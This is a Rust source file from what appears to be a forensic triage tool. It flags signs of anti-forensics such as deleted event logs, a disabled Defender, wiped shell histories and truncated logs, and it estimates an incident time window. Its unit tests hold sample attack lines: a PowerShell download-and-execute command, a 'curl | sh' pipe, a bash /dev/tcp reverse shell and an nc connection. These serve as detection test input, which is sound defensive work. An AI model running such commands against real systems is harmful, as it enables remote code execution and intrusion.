    }
    if !buckets.is_empty() {
        // The usual pace, from the ordinary intervals: the busiest tenth stays out of it.
        let mut sizes: Vec<usize> = buckets.values().map(|v| v.len()).collect();
        sizes.sort_unstable();
        sizes.truncate(sizes.len() - (sizes.len() / 10).max(1));
        let median = sizes.get(sizes.len() / 2).copied().unwrap_or(0);
        let threshold = (median * 5).max(30);
        let near_install = |b: i64| os_install.map(|o| (b * 600_000 - o).abs() <= 2 * 3_600_000).unwrap_or(false);
        let mut bursts: Vec<(&i64, &Vec<&FileRef>)> = buckets.iter().filter(|(b, v)| v.len() >= threshold && !near_install(**b)).collect();
        bursts.sort_by(|a, b| b.1.len().cmp(&a.1.len()));
        for (bucket, files) in bursts.into_iter().take(3) {
            let mut folders: BTreeMap<String, usize> = BTreeMap::new();
            for f in files {
                let p = f.path.replace('/', "\\");
                let dir = p.rsplit_once('\\').map(|(d, _)| d.to_string()).unwrap_or_default();
                *folders.entry(dir).or_default() += 1;
            }
            let mut folders: Vec<(String, usize)> = folders.into_iter().collect();
            folders.sort_by(|a, b| b.1.cmp(&a.1));
            let start = super::util::unix_ms_iso(bucket * 600_000);
            signals.push(Signal {
                kind: "deletion-burst",
                severity: "média",
                title: format!("{} arquivos apagados em 10 minutos", files.len()),
                detail: "Muitos itens apagados com a última alteração de metadados no mesmo intervalo (normalmente o momento da exclusão). Limpezas automáticas de temporários também fazem isso; veja de onde vieram.".into(),
                time: start.clone(),
                end: super::util::unix_ms_iso(bucket * 600_000 + 600_000),
                items: folders.into_iter().take(8).map(|(d, n)| format!("{} ({n})", if d.is_empty() { "raiz".to_string() } else { d })).collect(),
                actions: Vec::new(),
            });
        }
    }
    for (f, _, _) in findings {
        match f.action {
            "defender-disabled" => signals.push(Signal { kind: "defense-disabled", severity: "alta", title: "Proteção do Microsoft Defender desativada".into(), detail: f.message.clone(), time: f.time.clone(), end: None, items: Vec::new(), actions: Vec::new() }),
            "service" if field(f, "service.name").map(|n| n.eq_ignore_ascii_case("EventLog")).unwrap_or(false) && field(f, "service.start") == Some("desabilitado") => signals.push(Signal { kind: "eventlog-disabled", severity: "alta", title: "Serviço de log de eventos desativado".into(), detail: "O serviço EventLog está configurado para não iniciar: nada é registrado nos .evtx enquanto isso.".into(), time: f.time.clone(), end: None, items: Vec::new(), actions: Vec::new() }),
            _ => {}
        }
    }
    let exclusions_all: Vec<&Finding> = findings.iter().map(|(f, _, _)| f).filter(|f| f.action == "defender-exclusion").collect();
    if !exclusions_all.is_empty() {
        signals.push(Signal { kind: "defense-exclusion", severity: "média", title: format!("{} exclusão(ões) no Microsoft Defender", exclusions_all.len()), detail: "Pastas, processos ou extensões que o antivírus deixa de examinar. Ferramentas maliciosas costumam ser colocadas exatamente nelas.".into(), time: exclusions_all.iter().filter_map(|f| f.time.clone()).min(), end: None, items: exclusions_all.iter().take(20).map(|f| f.message.clone()).collect(), actions: Vec::new() });
    }
    let deleted_keys: Vec<&Finding> = findings.iter().map(|(f, _, _)| f).filter(|f| f.action == "deleted-key").collect();
    if !deleted_keys.is_empty() {
        let flagged = deleted_keys.iter().filter(|f| f.suspicious.is_some()).count();
        signals.push(Signal { kind: "registry-deleted", severity: if flagged > 0 { "média" } else { "baixa" }, title: format!("{} chave(s) do registro apagada(s) ainda legível(is)", deleted_keys.len()), detail: "Chaves removidas continuam no arquivo da colmeia até o espaço ser reutilizado; as de inicialização automática interessam mais.".into(), time: deleted_keys.iter().filter_map(|f| f.time.clone()).max(), end: None, items: deleted_keys.iter().filter(|f| f.suspicious.is_some()).chain(deleted_keys.iter().filter(|f| f.suspicious.is_none())).take(12).map(|f| f.message.clone()).collect(), actions: Vec::new() });
    }
    // Unix: shell histories emptied or pointed at /dev/null, logs truncated to zero.
    let wiped: Vec<&FileRef> = c.unix_logs.iter().filter(|f| {
        let name = f.path.rsplit('/').next().unwrap_or("");
        name.ends_with("_history") && (f.size == 0 || f.flags.iter().any(|x| x == "Link simbólico"))
    }).collect();
    if !wiped.is_empty() {
        signals.push(Signal { kind: "history-wiped", severity: "média", title: format!("{} histórico(s) do shell vazio(s) ou desviado(s)", wiped.len()), detail: "Um histórico com zero bytes ou trocado por um link (em geral para /dev/null) é a forma comum de não deixar rastro dos comandos.".into(), time: wiped.iter().filter_map(|f| f.modified.clone()).max(), end: None, items: wiped.iter().take(12).map(|f| format!("{}{}", f.path, if f.size == 0 { " · 0 bytes" } else { " · link" })).collect(), actions: Vec::new() });
    }
    let sizes: HashMap<String, u64> = c.unix_logs.iter().map(|f| (f.path.to_ascii_lowercase(), f.size)).collect();
    let truncated_logs: Vec<&FileRef> = c.unix_logs.iter().filter(|f| {
        let p = f.path.to_ascii_lowercase();
        f.size == 0 && p.starts_with("var/log/") && [".1", ".1.gz", "-1", ".0"].iter().any(|s| sizes.get(&format!("{p}{s}")).map(|n| *n > 0).unwrap_or(false))
    }).collect();
    if !truncated_logs.is_empty() {
        signals.push(Signal { kind: "log-truncated", severity: "média", title: format!("{} log(s) zerado(s)", truncated_logs.len()), detail: "O log atual está vazio, mas a versão anterior (rotacionada) tem conteúdo: alguém pode ter apagado o conteúdo sem remover o arquivo.".into(), time: truncated_logs.iter().filter_map(|f| f.modified.clone()).max(), end: None, items: truncated_logs.iter().take(12).map(|f| f.path.clone()).collect(), actions: Vec::new() });
    }
    signals.sort_by(|a, b| severity_rank(a.severity).cmp(&severity_rank(b.severity)).then_with(|| a.time.cmp(&b.time)));

    // ---- probable incident window
    report(4, "Procurando a janela do incidente");
    let window = incident_window(findings, &stories, &signals, os_install);
    report(5, "Conclusões prontas");
    Ok(Insights { stories, stories_total, signals, window, paths, logs })
}

struct Candidate {
    ms: i64,
    weight: u32,
    label: String,
    message: String,
    time: String,
}

fn incident_window(findings: &[(Finding, String, bool)], stories: &[Story], signals: &[Signal], os_install: Option<i64>) -> Option<Window> {
    let now = chrono::Utc::now().timestamp_millis();
    let ok = |ms: i64| ms > 788_918_400_000 && ms < now + 86_400_000 && os_install.map(|o| ms > o - 86_400_000 && (ms - o).abs() > 2 * 3_600_000).unwrap_or(true);
    let mut cands: Vec<Candidate> = Vec::new();
    let mut seen: HashSet<(i64, String)> = HashSet::new();
    let mut push = |time: &str, weight: u32, label: &str, message: &str, cands: &mut Vec<Candidate>| {
        let Some(ms) = iso_ms(time) else { return };
        if !ok(ms) || !seen.insert((ms, message.to_string())) {
            return;
        }
        cands.push(Candidate { ms, weight, label: label.to_string(), message: message.to_string(), time: time.to_string() });
    };
    for (f, _, _) in findings {
        let Some(t) = f.time.as_deref() else { continue };
        if f.suspicious.is_some() {
            push(t, 3, role_label(role_of(f.action, f.category)), &f.message, &mut cands);
        } else if f.action == "account" && f.fields.get("user.id").and_then(|v| v.as_u64()).map(|r| r >= 1000).unwrap_or(false) {
            push(t, 1, "Conta", &f.message, &mut cands);
        }
    }
    for s in stories.iter().filter(|s| s.attention == "alta") {
        for e in &s.evidence {
            if let Some(t) = e.time.as_deref() {
                push(t, if e.suspicious.is_some() { 3 } else { 1 }, role_label(e.role), &e.message, &mut cands);
            }
        }
    }
    for s in signals {
        let Some(t) = s.time.as_deref() else { continue };
        let (w, label) = match s.kind {
            "log-cleared" => (4, "Limpeza de log"),
            "log-gap" => (3, "Registros removidos"),
            "evtx-deleted" => (2, "Log apagado"),
            "deletion-burst" => (2, "Exclusões em massa"),
            "defense-disabled" | "eventlog-disabled" => (3, "Defesas"),
            _ => continue,
        };
        push(t, w, label, &s.title, &mut cands);
    }
    if cands.len() < 3 {
        return None;
    }
    cands.sort_by_key(|c| c.ms);
    const SPAN: i64 = 6 * 3_600_000;
    let mut best: Option<(u32, usize, usize)> = None;
    let mut j = 0;
    for i in 0..cands.len() {
        j = j.max(i);
        while j + 1 < cands.len() && cands[j + 1].ms - cands[i].ms <= SPAN {
            j += 1;
        }
        let labels: HashSet<&str> = cands[i..=j].iter().map(|c| c.label.as_str()).collect();
        let score = cands[i..=j].iter().map(|c| c.weight).sum::<u32>() + 3 * labels.len() as u32;
        if best.map(|b| score > b.0).unwrap_or(true) {
            best = Some((score, i, j));
        }
    }
    let (_, mut i, mut j) = best?;
    // Grow to the natural edges of the cluster (gaps under 2 h), up to 72 h.
    while i > 0 && cands[i].ms - cands[i - 1].ms <= 2 * 3_600_000 && cands[j].ms - cands[i - 1].ms <= 72 * 3_600_000 {
        i -= 1;
    }
    while j + 1 < cands.len() && cands[j + 1].ms - cands[j].ms <= 2 * 3_600_000 && cands[j + 1].ms - cands[i].ms <= 72 * 3_600_000 {
        j += 1;
    }
    let inside = &cands[i..=j];
    let mut reasons: BTreeMap<String, usize> = BTreeMap::new();
    for c in inside {
        *reasons.entry(c.label.clone()).or_default() += 1;
    }
    if reasons.len() < 2 || inside.len() < 3 {
        return None;
    }
    let mut reasons: Vec<(String, usize)> = reasons.into_iter().collect();
    reasons.sort_by(|a, b| b.1.cmp(&a.1));
    let mut top: Vec<&Candidate> = inside.iter().collect();
    top.sort_by(|a, b| b.weight.cmp(&a.weight).then(a.ms.cmp(&b.ms)));
    top.truncate(12);
    top.sort_by_key(|c| c.ms);
    Some(Window {
        start: inside[0].time.clone(),
        end: inside[inside.len() - 1].time.clone(),
        start_ms: inside[0].ms,
        end_ms: inside[inside.len() - 1].ms,
        score: inside.iter().map(|c| c.weight).sum(),
        count: inside.len(),
        reasons,
        moments: top.into_iter().map(|c| Moment { time: c.time.clone(), label: c.label.clone(), message: c.message.clone() }).collect(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn paths_are_found_in_command_lines() {
        assert_eq!(paths_in("C:\\Windows\\System32\\rundll32.exe C:\\Users\\Public\\x.dll,Start", false), vec!["C:\\Windows\\System32\\rundll32.exe", "C:\\Users\\Public\\x.dll"]);
        assert_eq!(paths_in("C:\\Program Files\\Some App\\run.exe -k netsvcs", false), vec!["C:\\Program Files\\Some App\\run.exe"]);
        assert_eq!(paths_in("\"C:\\Program Files\\A B\\c.exe\" /silent", false), vec!["C:\\Program Files\\A B\\c.exe"]);
        assert_eq!(paths_in("C:\\Windows\\system32\\userinit.exe,C:\\Users\\Public\\u.exe,", false), vec!["C:\\Windows\\system32\\userinit.exe", "C:\\Users\\Public\\u.exe"]);
        assert_eq!(paths_in("%windir%\\system32\\SecurityHealthSystray.exe", false), vec!["%windir%\\system32\\SecurityHealthSystray.exe"]);
        assert_eq!(paths_in("powershell -nop -c iex(iwr http://198.51.100.7/x.ps1)", false), Vec::<String>::new());
        assert_eq!(paths_in("cmd.exe /c whoami", false), Vec::<String>::new());
        assert_eq!(paths_in("curl -s http://x/a.sh | sh; chmod +x /tmp/.x/run && /tmp/.x/run", true), vec!["/tmp/.x/run"]);
        assert!(paths_in("bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", true).is_empty());
    }

    #[test]
    fn cited_paths_are_normalized() {
        let c = normalize("%APPDATA%\\upd.exe", Some("ana")).unwrap();
        assert_eq!((c.drive, c.rel.as_str()), (Some('c'), "Users\\ana\\AppData\\Roaming\\upd.exe"));
        let c = normalize("\\Device\\HarddiskVolume3\\Users\\ana\\Downloads\\mimi.exe", None).unwrap();
        assert_eq!((c.drive, c.key()), (None, "users\\ana\\downloads\\mimi.exe".to_string()));
        assert_eq!(normalize("\\SystemRoot\\System32\\drivers\\x.sys", None).unwrap().key(), "windows\\system32\\drivers\\x.sys");
        assert_eq!(normalize("system32\\DRIVERS\\y.sys", None).unwrap().key(), "windows\\system32\\drivers\\y.sys");
        assert_eq!(normalize("{6D809377-6AF0-444B-8957-A3773F02200E}\\App\\a.exe", None).unwrap().key(), "program files\\app\\a.exe");
        assert_eq!(normalize("%TEMP%\\a.exe", None).unwrap().key(), "windows\\temp\\a.exe");
        assert_eq!(normalize("%LOCALAPPDATA%\\x.exe", None).unwrap().key(), "users\\*\\appdata\\local\\x.exe");
        assert_eq!(normalize("/tmp/.x/run", None).unwrap().display(), "/tmp/.x/run");
        assert!(normalize("Microsoft.Windows.Explorer", None).is_none());
        let c = normalize("c:\\users\\ana\\downloads\\mimi.exe", None).unwrap();
        assert!(c.user_writable() && c.staging() && c.executable() && !c.system());
        assert!(normalize("%APPDATA%\\upd.exe", Some("ana")).unwrap().staging());
        let c = normalize("C:\\Users\\ana\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe", None).unwrap();
        assert!(c.user_writable() && !c.staging());
        assert!(!normalize("C:\\Program Files\\App\\a.exe", None).unwrap().user_writable());
        assert!(normalize("C:\\Windows\\System32\\cmd.exe", None).unwrap().system());
    }

    #[test]
    fn hosts_are_found() {
        assert_eq!(hosts_in("powershell iex(iwr http://198.51.100.7/x.ps1)"), vec!["198.51.100.7"]);
        assert_eq!(hosts_in("https://user@mega.nz:443/file/abc"), vec!["mega.nz"]);
        assert_eq!(hosts_in("bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"), vec!["203.0.113.9"]);
        assert!(hosts_in("ping 127.0.0.1 and 0.0.0.0").is_empty());
        assert!(hosts_in("C:\\Windows\\assembly\\GAC\\v4.0_1.0.0.0__31bf3856 and 6.0.0.0").is_empty());
        assert_eq!(hosts_in("ssh root@203.0.113.9 -p 22 ; nc 10.1.2.3 4444"), vec!["203.0.113.9", "10.1.2.3"]);
    }

    #[test]
    fn log_checks_find_clears_and_gaps() {
        let r = |id: u64, ev: u32, t: &str| Rec { id, time: Some(t.into()), event: ev, provider: if matches!(ev, 104 | 1102) { "Microsoft-Windows-Eventlog".into() } else { "X".into() }, user: "joao".into(), channel: "System".into() };
        let recs = vec![r(1, 1102, "2026-11-30T22:00:00Z"), r(2, 4624, "2026-11-30T22:01:00Z"), r(3, 4624, "2026-11-30T22:02:00Z"), r(9, 4688, "2026-11-30T23:00:00Z"), r(10, 4688, "2026-11-30T23:01:00Z")];
        let l = check_log("Security.evtx", recs, 0);
        assert_eq!(l.clears.len(), 1);
        assert_eq!(l.clears[0].channel, "Security");
        assert_eq!(l.clears[0].user, "joao");
        assert_eq!(l.gaps.len(), 1);
        assert_eq!((l.gaps[0].after, l.gaps[0].before, l.gaps[0].missing), (3, 9, 5));
        assert_eq!(l.first.as_deref(), Some("2026-11-30T22:00:00Z"));
        let xml = r#"<Event><System><Provider Name="Microsoft-Windows-Eventlog" Guid="{x}"/><EventID>104</EventID><Channel>System</Channel></System><UserData><LogFileCleared><SubjectUserName>ana</SubjectUserName><Channel>Microsoft-Windows-Sysmon/Operational</Channel></LogFileCleared></UserData></Event>"#;
        assert_eq!(tag_text(xml, "EventID", false).as_deref(), Some("104"));
        assert_eq!(tag_text(xml, "Channel", true).as_deref(), Some("Microsoft-Windows-Sysmon/Operational"));
        assert_eq!(attr(xml, "Provider", "Name").as_deref(), Some("Microsoft-Windows-Eventlog"));
    }

    #[test]
    fn window_finds_the_dense_cluster() {
        let f = |t: &str, action: &'static str, flag: bool| (Finding::new(Some(t.into()), "persistence", action, format!("{action} {t}")).flag(flag.then(|| "x".to_string())), String::new(), false);
        let findings = vec![
            (Finding::new(Some("2024-01-01T10:00:00Z".into()), "host", "os", "Sistema"), String::new(), false),
            f("2024-01-01T10:30:00Z", "service", true),
            f("2026-11-30T22:00:00Z", "autorun", true),
            f("2026-11-30T22:10:00Z", "bam", true),
            f("2026-11-30T23:00:00Z", "download", true),
            f("2025-06-01T08:00:00Z", "autorun", true),
        ];
        let os = iso_ms("2024-01-01T10:00:00Z");
        let w = incident_window(&findings, &[], &[], os).unwrap();
        assert_eq!(w.start, "2026-11-30T22:00:00Z");
        assert_eq!(w.end, "2026-11-30T23:00:00Z");
        assert_eq!(w.count, 3);
    }
}
